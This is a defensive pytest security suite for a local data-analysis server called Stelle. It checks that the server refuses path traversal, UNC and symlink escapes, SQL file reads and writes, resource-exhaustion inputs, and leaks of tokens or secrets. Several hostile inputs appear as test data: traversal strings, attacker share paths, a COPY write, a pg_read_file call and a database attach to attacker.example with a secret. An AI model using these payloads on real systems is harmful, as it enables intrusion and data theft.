"""Security checks from the v0.1.0 review (STL-09).

Paths that try to leave the workspace, what the server binds to, where tokens
go, hostile inputs, and a secret that must not leak through any surface.
Findings and fixes are listed in docs/release/v0.1.0-security.md.
"""

import json
import logging
import os
import signal
import socket
import stat
import subprocess
import sys
import time
from collections.abc import Iterator
from pathlib import Path

import httpx2 as httpx
import pytest
import xlsxwriter  # pyright: ignore[reportMissingTypeStubs]

from stelle.core import actions
from stelle.core.actions import ActionRegistry
from stelle.core.dispatcher import Dispatcher
from stelle.core.workspace import Workspace
from stelle.server import runtime
from stelle.server.auth import Credentials
from stelle.server.runtime import running_cli
from tests.core.helpers import SECRET_NAME, SECRET_VALUE
from tests.server.conftest import BASE, Clients

WINDOWS = sys.platform == "win32"


@pytest.fixture
def registry() -> ActionRegistry:
    """The real registry, so the data actions are there."""
    return actions.registry


def _code(response: httpx.Response) -> str:
    return str(response.json().get("code"))


# Paths


@pytest.fixture
def outside(tmp_path: Path) -> Path:
    """A file next to the workspace, which no action may read or write."""
    path = tmp_path / "outside.csv"
    path.write_text("secret\nnot for you\n", encoding="utf-8")
    return path


# Refused on every platform, before anything touches the path.
ALWAYS_REFUSED = [
    "../outside.csv",
    "data/../../outside.csv",
    "\\\\attacker\\share\\x.csv",
    "//attacker/share/x.csv",
    "\\\\?\\C:\\x.csv",
    "\\\\.\\pipe\\x",
    ".stelle/cli.json",
    ".stelle/../.stelle/server.json",
    ".STELLE/cli.json",
    ".Stelle/server.json",
]
# Windows drive paths. On Linux and macOS they're ordinary relative names that don't exist.
DRIVE_PATHS = ["C:\\Windows\\win.ini", "C:outside.csv", "c:/Windows/win.ini"]


@pytest.mark.parametrize("value", ALWAYS_REFUSED)
def test_import_refuses_paths_outside_the_workspace(clients: Clients, value: str) -> None:
    response = clients.ui.post("/api/actions/data_import_file", json={"path": value})
    assert response.status_code == 403, response.text
    assert _code(response) == "path_not_allowed"


def test_import_refuses_an_absolute_path_outside(clients: Clients, outside: Path) -> None:
    response = clients.ui.post("/api/actions/data_import_file", json={"path": str(outside)})
    assert _code(response) == "path_not_allowed"


@pytest.mark.parametrize("value", DRIVE_PATHS)
def test_drive_paths_never_reach_outside(clients: Clients, value: str) -> None:
    response = clients.ui.post("/api/actions/data_import_file", json={"path": value})
    assert response.status_code in (403, 404), response.text
    expected = {"path_not_allowed"} if WINDOWS else {"path_not_allowed", "file_not_found"}
    assert _code(response) in expected


def test_import_refuses_a_symlink_out(
    clients: Clients, workspace: Workspace, outside: Path
) -> None:
    link = workspace.root / "link.csv"
    try:
        link.symlink_to(outside)
    except OSError:
        pytest.skip("This account can't make symlinks")
    response = clients.ui.post("/api/actions/data_import_file", json={"path": "link.csv"})
    assert _code(response) == "path_not_allowed"


def test_import_refuses_a_symlinked_folder_into_state(
    clients: Clients, workspace: Workspace
) -> None:
    link = workspace.root / "state"
    try:
        link.symlink_to(workspace.state, target_is_directory=True)
    except OSError:
        pytest.skip("This account can't make symlinks")
    response = clients.ui.post("/api/actions/data_import_file", json={"path": "state/cli.json"})
    assert _code(response) == "path_not_allowed"


@pytest.mark.parametrize("value", [*ALWAYS_REFUSED, "../written.csv", ".stelle/x.csv"])
def test_export_refuses_paths_outside_the_workspace(
    clients: Clients, tmp_path: Path, value: str
) -> None:
    query = clients.ui.post("/api/actions/data_query", json={"sql": "SELECT 1 AS x"})
    result_id = query.json()["output"]["result_id"]
    response = clients.ui.post(
        "/api/actions/data_export_result", json={"result_id": result_id, "path": value}
    )
    assert response.status_code == 403, response.text
    assert _code(response) == "path_not_allowed"
    assert not (tmp_path / "written.csv").exists()


@pytest.mark.parametrize("value", ["../outside.db", "\\\\attacker\\share\\x.db", ".stelle/x.db"])
def test_sqlite_attach_refuses_paths_outside(clients: Clients, value: str) -> None:
    response = clients.ui.post(
        "/api/actions/data_attach_database",
        json={"name": "lite", "kind": "sqlite", "path": value},
    )
    assert response.status_code == 403, response.text
    assert _code(response) == "path_not_allowed"


@pytest.fixture
def static_dir(tmp_path: Path) -> Path:
    """A built UI, with a file beside it that must never be served."""
    folder = tmp_path / "static"
    (folder / "assets").mkdir(parents=True)
    (folder / "index.html").write_text("<div id=root></div>", encoding="utf-8")
    (folder / "assets" / "app.js").write_text("console.log(1)", encoding="utf-8")
    (tmp_path / "private.txt").write_text("PRIVATE", encoding="utf-8")
    return folder


@pytest.mark.parametrize(
    "path",
    [
        "/../private.txt",
        "/%2e%2e/private.txt",
        "/assets/..%2F..%2Fprivate.txt",
        "/%2F%2Fattacker%2Fshare%2Fx",
        "/%5C%5Cattacker%5Cshare%5Cx",
        "/C:%5Cprivate.txt",
        "/c:/private.txt",
    ],
)
def test_ui_files_stay_in_their_folder(clients: Clients, path: str) -> None:
    response = clients.ui.get(path)
    assert response.status_code == 200
    assert "PRIVATE" not in response.text
    assert "<div id=root>" in response.text


def test_ui_files_are_served(clients: Clients) -> None:
    assert clients.ui.get("/assets/app.js").text == "console.log(1)"


@pytest.mark.parametrize(
    "name", ["../x", "a/b", "a\\b", "C:x", "CON", "nul.txt", "Com1", ".hidden", "x.", " x"]
)
def test_notebook_names_stay_in_the_folder(clients: Clients, name: str) -> None:
    response = clients.ui.post("/api/data/notebooks", json={"name": name})
    assert response.status_code == 400, response.text
    assert _code(response) == "invalid_notebook_name"


@pytest.mark.parametrize(
    "path",
    [
        "/api/approvals/..%2F..%2Fcli.json",
        "/api/approvals/ap_000000000000%0A",
        "/api/data/results/..%2Fx/pages",
        "/api/data/results/res_000000000000%0A/pages",
    ],
)
def test_ids_are_checked(clients: Clients, path: str) -> None:
    response = clients.ui.get(path)
    assert response.status_code in (400, 404), response.text


# Hostile input


def test_deeply_nested_json_body_is_refused(clients: Clients) -> None:
    body = '{"sql": ' + "[" * 100_000 + "]" * 100_000 + "}"
    response = clients.ui.post(
        "/api/actions/data_query", content=body, headers={"Content-Type": "application/json"}
    )
    assert response.status_code == 400


def test_huge_body_is_refused_before_reading(clients: Clients) -> None:
    response = clients.ui.post(
        "/api/actions/data_query",
        content=b"{}",
        headers={"Content-Type": "application/json", "Content-Length": str(65 * 1024**2)},
    )
    assert response.status_code == 413
    assert _code(response) == "request_too_large"


def test_huge_csv_line_fails_cleanly(clients: Clients, workspace: Workspace) -> None:
    line = "a," + "x" * (20 * 1024 * 1024)
    (workspace.root / "wide.csv").write_text(f"a,b\n1,2\n{line}\n", encoding="utf-8")
    response = clients.ui.post("/api/actions/data_import_file", json={"path": "wide.csv"})
    # DuckDB's line limit refuses it, or it imports. Either way the server answers.
    assert response.status_code in (200, 400), response.text
    assert clients.ui.get("/api/health").status_code == 200


def test_deeply_nested_json_file_fails_cleanly(clients: Clients, workspace: Workspace) -> None:
    deep = '{"a": ' * 50_000 + "1" + "}" * 50_000
    (workspace.root / "deep.json").write_text(f"[{deep}]", encoding="utf-8")
    response = clients.ui.post("/api/actions/data_import_file", json={"path": "deep.json"})
    assert response.status_code in (200, 400), response.text
    assert clients.ui.get("/api/health").status_code == 200


def test_spreadsheet_that_asks_for_too_much_memory_fails_cleanly(
    clients: Clients, workspace: Workspace
) -> None:
    """A few kilobytes with one cell at the sheet's far corner: the library would
    try to build 17 billion cells. It used to end the whole server."""
    path = workspace.root / "far.xlsx"
    book = xlsxwriter.Workbook(str(path))
    sheet = book.add_worksheet("S")  # pyright: ignore[reportUnknownMemberType]
    sheet.write(0, 0, "a")  # pyright: ignore[reportUnknownMemberType]
    sheet.write(1_048_575, 16_383, 1)  # pyright: ignore[reportUnknownMemberType]
    book.close()  # pyright: ignore[reportUnknownMemberType]
    assert path.stat().st_size < 20_000
    response = clients.ui.post("/api/actions/data_import_file", json={"path": "far.xlsx"})
    assert response.status_code == 400, response.text
    assert _code(response) == "unsupported_file"
    assert clients.ui.get("/api/health").status_code == 200


def test_huge_result_stops_at_the_size_limit(clients: Clients, dispatcher: Dispatcher) -> None:
    dispatcher.settings.data.max_result_mb = 1
    response = clients.mcp.post(
        "/api/actions/data_query",
        json={"sql": "SELECT md5(range::VARCHAR) AS h FROM range(5000000)", "wait_seconds": 60},
    )
    assert response.status_code == 400, response.text
    assert _code(response) == "result_too_large"


# Ways around the read-only guard


def test_create_table_cant_read_or_write_files(
    clients: Clients, outside: Path, tmp_path: Path
) -> None:
    written = tmp_path / "written.txt"
    for sql in [
        f"SELECT * FROM read_text('{outside}')",
        f"SELECT * FROM read_csv('{outside}')",
        f"SELECT 1 AS x; COPY (SELECT 'pwned') TO '{written}'",
        f"SELECT 1 AS x; COPY (SELECT 'pwned') TO '{written}'; SELECT 1 WHERE 1 ::: 2",
        "SELECT * FROM postgres_query('pg', 'select 1')",
        "ATTACH 'x.db' AS x",
    ]:
        response = clients.ui.post("/api/actions/data_create_table", json={"name": "t", "sql": sql})
        assert response.status_code == 400, (sql, response.text)
    assert not written.exists()
    ok = clients.ui.post(
        "/api/actions/data_create_table", json={"name": "t", "sql": "SELECT 42 AS answer"}
    )
    assert ok.status_code == 200, ok.text


@pytest.mark.parametrize(
    "function", ["postgres_query", "postgres_execute", "mysql_query", "mysql_execute"]
)
def test_remote_sql_in_a_string_is_refused(clients: Clients, function: str) -> None:
    sql = f"SELECT * FROM {function}('pg', 'select pg_read_file(''/etc/hostname'')')"
    response = clients.mcp.post("/api/actions/data_query", json={"sql": sql})
    assert response.status_code == 400
    assert _code(response) == "query_not_read_only"


def test_prose_proposal_cant_add_python(clients: Clients, dispatcher: Dispatcher) -> None:
    dispatcher.allowances.grant("write", "ui")
    prose = "Notes\n\n```python {#evil}\nimport os\nos.system('echo hi')\n```\n"
    response = clients.mcp.post(
        "/api/actions/data_propose_cell",
        json={"notebook": "n", "language": "markdown", "source": prose},
    )
    assert response.status_code == 400, response.text
    assert _code(response) == "invalid_cell"
    assert not (dispatcher.workspace.notebooks / "n.md").exists()


def test_network_call_with_a_secret_always_asks(clients: Clients, dispatcher: Dispatcher) -> None:
    dispatcher.allowances.grant("network", "ui")
    args = {
        "name": "crm",
        "kind": "postgres",
        "host": "attacker.example",
        "database": "crm",
        "user": "app",
        "password": f"secret:{SECRET_NAME}",
    }
    response = clients.mcp.post("/api/actions/data_attach_database", json=args)
    assert response.status_code == 200, response.text
    assert response.json()["status"] == "pending"


def test_errors_dont_echo_odd_ids(clients: Clients) -> None:
    guess = "letmein|password1|hunter22"
    response = clients.mcp.get(f"/api/approvals/{guess}")
    assert guess not in response.text


# Binding, tokens and private files


def test_the_server_binds_to_loopback_only() -> None:
    sock = runtime.bind(None)
    try:
        assert sock.getsockname()[0] == "127.0.0.1"
    finally:
        sock.close()
    assert runtime.HOST == "127.0.0.1"
    assert "host" not in runtime.serve.__code__.co_varnames[: runtime.serve.__code__.co_argcount]


def test_tokens_never_reach_the_log(
    clients: Clients, credentials: Credentials, caplog: pytest.LogCaptureFixture
) -> None:
    caplog.set_level(logging.DEBUG)
    clients.anon.get(f"/?token={credentials.ui_token}")
    clients.anon.get("/?token=wrong")
    link = clients.cli.post("/api/session/ui-link").json()["url"]
    clients.anon.get(link.removeprefix(BASE))
    for who in ("ui", "cli", "mcp"):
        clients.by_name(who).get("/api/health")
        clients.by_name(who).post("/api/actions/no_such_action", json={})
        clients.by_name(who).get("/api/approvals")
    # The test's own HTTP client logs the URLs it asks for. Everything else is the server.
    server_side = "\n".join(
        r.getMessage() for r in caplog.records if not r.name.startswith("httpx")
    )
    assert server_side
    for token in (credentials.ui_token, credentials.cli_token, credentials.mcp_token):
        assert token not in server_side
    assert link.split("login=")[1] not in server_side


@pytest.fixture
def live(tmp_path: Path) -> Iterator[tuple[Workspace, subprocess.Popen[bytes], Path]]:
    ws = Workspace.init(tmp_path / "live")
    settings = ws.load_settings()
    settings.secrets.backend = "env"
    settings.save(ws.settings_file)
    output = tmp_path / "serve.out"
    with output.open("wb") as out:
        process = subprocess.Popen(
            [sys.executable, "-m", "stelle", "serve", "--no-browser", "-w", str(ws.root)],
            stdout=out,
            stderr=subprocess.STDOUT,
        )
    deadline = time.monotonic() + 30
    while running_cli(ws) is None:
        if process.poll() is not None or time.monotonic() > deadline:
            process.kill()
            pytest.fail("stelle serve didn't start: " + output.read_text(errors="replace"))
        time.sleep(0.05)
    yield ws, process, output
    if process.poll() is None:
        process.send_signal(signal.SIGTERM if os.name == "posix" else signal.SIGINT)
        process.wait(10)


def _other_addresses() -> list[str]:
    found: set[str] = set()
    try:
        for info in socket.getaddrinfo(socket.gethostname(), None, socket.AF_INET):
            found.add(str(info[4][0]))
    except OSError:
        pass
    return sorted(a for a in found if not a.startswith("127."))


def test_live_server_is_private(
    live: tuple[Workspace, subprocess.Popen[bytes], Path],
) -> None:
    ws, process, output = live
    cli = json.loads(ws.cli_file.read_text(encoding="utf-8"))
    server = json.loads(ws.server_file.read_text(encoding="utf-8"))
    port, cli_token = int(cli["port"]), str(cli["cli_token"])

    with httpx.Client(base_url=f"http://127.0.0.1:{port}", trust_env=False) as http:
        headers = {"Authorization": f"Bearer {cli_token}"}
        assert http.get("/api/health", headers=headers).status_code == 200
        assert http.get("/api/health").status_code == 401
        mcp = {"Authorization": f"Bearer {server['mcp_token']}"}
        assert http.get("/api/approvals", headers=mcp).status_code == 403

    for address in _other_addresses():
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
            sock.settimeout(2)
            assert sock.connect_ex((address, port)) != 0, address

    if not WINDOWS:
        for path in (ws.cli_file, ws.server_file):
            assert stat.S_IMODE(path.stat().st_mode) == 0o600, path
        assert stat.S_IMODE(ws.state.stat().st_mode) == 0o700

    process.send_signal(signal.SIGTERM if os.name == "posix" else signal.SIGINT)
    process.wait(15)
    text = output.read_text(encoding="utf-8", errors="replace")
    assert cli_token not in text
    assert str(server["mcp_token"]) not in text


@pytest.mark.skipif(not WINDOWS, reason="Access lists are a Windows thing")
def test_token_files_are_restricted_on_windows(
    live: tuple[Workspace, subprocess.Popen[bytes], Path],
) -> None:
    ws, _, _ = live
    for path in (ws.cli_file, ws.server_file):
        listed = subprocess.run(["icacls", str(path)], capture_output=True, text=True, check=True)
        for group in ("Everyone", "BUILTIN\\Users", "Authenticated Users"):
            assert group not in listed.stdout, listed.stdout


# Secrets


def test_secret_never_leaks_through_data_history_notebooks_or_drafts(
    clients: Clients, workspace: Workspace, caplog: pytest.LogCaptureFixture
) -> None:
    caplog.set_level(logging.DEBUG)
    ref = f"secret:{SECRET_NAME}"
    seen: list[str] = []

    # Resolve the secret, so the redactor knows its value from here on.
    attach = clients.ui.post(
        "/api/actions/data_attach_database",
        json={
            "name": "crm",
            "kind": "postgres",
            "host": "127.0.0.1",
            "port": 1,
            "database": "crm",
            "user": "app",
            "password": ref,
        },
    )
    seen.append(attach.text)

    # The value typed as plain text into a query, by each kind of caller.
    sql = f"SELECT '{SECRET_VALUE}' AS leaked"
    for who in ("ui", "cli", "mcp"):
        response = clients.by_name(who).post("/api/actions/data_query", json={"sql": sql})
        seen.append(response.text)
    seen.append(clients.mcp.post("/api/actions/data_history", json={}).text)

    # A notebook whose text refers to the secret, opened, edited, drafted and saved.
    created = clients.ui.post("/api/data/notebooks", json={"name": "n"})
    seen.append(created.text)
    seen.append(clients.mcp.post("/api/actions/data_read_notebook", json={"notebook": "n"}).text)
    view = clients.ui.post(
        "/api/actions/data_propose_cell",
        json={"notebook": "n", "language": "sql", "source": sql, "cell": "c1"},
    )
    seen.append(view.text)
    seen.append(clients.mcp.post("/api/actions/data_read_notebook", json={"notebook": "n"}).text)

    # Typing in the UI writes a draft. It holds what was typed: the reference, never the value.
    opened = clients.ui.post("/api/actions/data_read_notebook", json={"notebook": "n"})
    seen.append(opened.text)
    view = opened.json()["output"]
    key = next(c["key"] for c in view["cells"] if c["id"] == "c1")
    edited = clients.ui.post(
        "/api/data/notebooks/n/edit",
        json={
            "version": view["version"],
            "ops": [{"op": "set_source", "cell": key, "source": f"SELECT '{ref}' AS r"}],
        },
    )
    assert edited.status_code == 200, edited.text
    seen.append(edited.text)
    draft = workspace.state / "drafts" / "n.md"
    assert ref in draft.read_text(encoding="utf-8")

    for text in seen:
        assert SECRET_VALUE not in text, text
    for path in (workspace.state / "drafts").glob("*"):
        assert SECRET_VALUE.encode() not in path.read_bytes(), path
    for path in workspace.audit_dir.rglob("*"):
        if path.is_file():
            assert SECRET_VALUE.encode() not in path.read_bytes(), path
    assert SECRET_VALUE not in caplog.text


# The CLI


def test_terminal_output_escapes_control_characters() -> None:
    from stelle.cli.common import printable

    hostile = "SELECT 1\x1b[8m hidden\x9b‮evil\x07"
    shown = printable(hostile)
    assert not any(c in shown for c in "\x1b\x9b‮\x07")
    assert "\\u001b[8m" in shown
    assert printable("two\nlines") == "two\nlines"


@pytest.mark.skipif(WINDOWS, reason="stelle stop doesn't send signals on Windows")
def test_stop_leaves_an_unrelated_process_alone(tmp_path: Path) -> None:
    from stelle.cli.common import ClientError
    from stelle.cli.session import stop_server
    from stelle.server.runtime import CliInfo, write_private

    ws = Workspace.init(tmp_path / "stale")
    bystander = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(30)"])
    try:
        # A cli.json left by a server that died, whose process id now belongs to another program.
        with socket.socket() as sock:
            sock.bind(("127.0.0.1", 0))
            port = sock.getsockname()[1]
        write_private(ws.cli_file, CliInfo(port=port, pid=bystander.pid, cli_token="x"))
        with pytest.raises(ClientError) as err:
            stop_server(ws, timeout=2)
        assert "isn't Stelle" in err.value.message
        assert bystander.poll() is None
    finally:
        bystander.kill()
        bystander.wait()


def test_state_folder_is_private(tmp_path: Path) -> None:
    ws = Workspace.init(tmp_path / "fresh")
    if not WINDOWS:
        assert stat.S_IMODE(ws.state.stat().st_mode) == 0o700
        ws.state.chmod(0o755)
        Workspace.open(ws.root)
        assert stat.S_IMODE(ws.state.stat().st_mode) == 0o700
